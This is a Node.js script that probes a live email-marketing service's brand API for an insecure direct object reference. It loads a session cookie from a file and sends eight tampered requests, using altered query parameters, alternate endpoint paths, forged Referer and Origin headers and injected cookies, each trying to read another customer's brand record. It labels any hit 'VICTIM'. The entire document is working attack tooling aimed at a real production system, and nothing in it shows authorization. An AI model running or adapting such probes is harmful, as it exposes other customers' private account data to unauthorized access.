const fs = require('fs');
const V = '6b357f7fe0e24c98ccb52033';
const COOKIE = fs.readFileSync('cookie1.txt', 'utf8');

const call = async (path, headers = {}) => {
  const r = await fetch('https://app.omnisend.com' + path, {
    headers: { cookie: COOKIE, accept: 'application/json', ...headers },
  });
  const t = (await r.text()).replace(/\s+/g, ' ');
  return { s: r.status, v: t.includes(V), t: t.slice(0, 130) };
};

(async () => {
  const cases = [
    ['q brandID', `/REST/brands/v1/brand?brandID=${V}`, {}],
    ['q _brandId', `/REST/brands/v1/brand?_brandId=${V}`, {}],
    ['q brandId incl', `/REST/brands/v1/brand?include=all&brandId=${V}`, {}],
    ['path /REST/brands/v2/brand', `/REST/brands/v2/brand?brandId=${V}`, {}],
    ['path /REST/brands/v1/brand/info', `/REST/brands/v1/brand/info?brandId=${V}`, {}],
    ['referer brand path', `/REST/brands/v1/brand`, { referer: `https://app.omnisend.com/brand/${V}/dashboard`, origin: 'https://app.omnisend.com' }],
    ['referer + q', `/REST/brands/v1/brand?brandId=${V}`, { referer: `https://app.omnisend.com/brand/${V}/dashboard` }],
    ['cookie brandId', `/REST/brands/v1/brand`, { cookie: `${COOKIE}; brandId=${V}; brandId_=${V}` }],
  ];
  for (const [l, p, h] of cases) {
    const r = await call(p, h);
    console.log(`${r.s} ${r.v ? 'VICTIM ' : 'own    '} ${l}   ${r.t.slice(0, 90)}`);
  }
})();
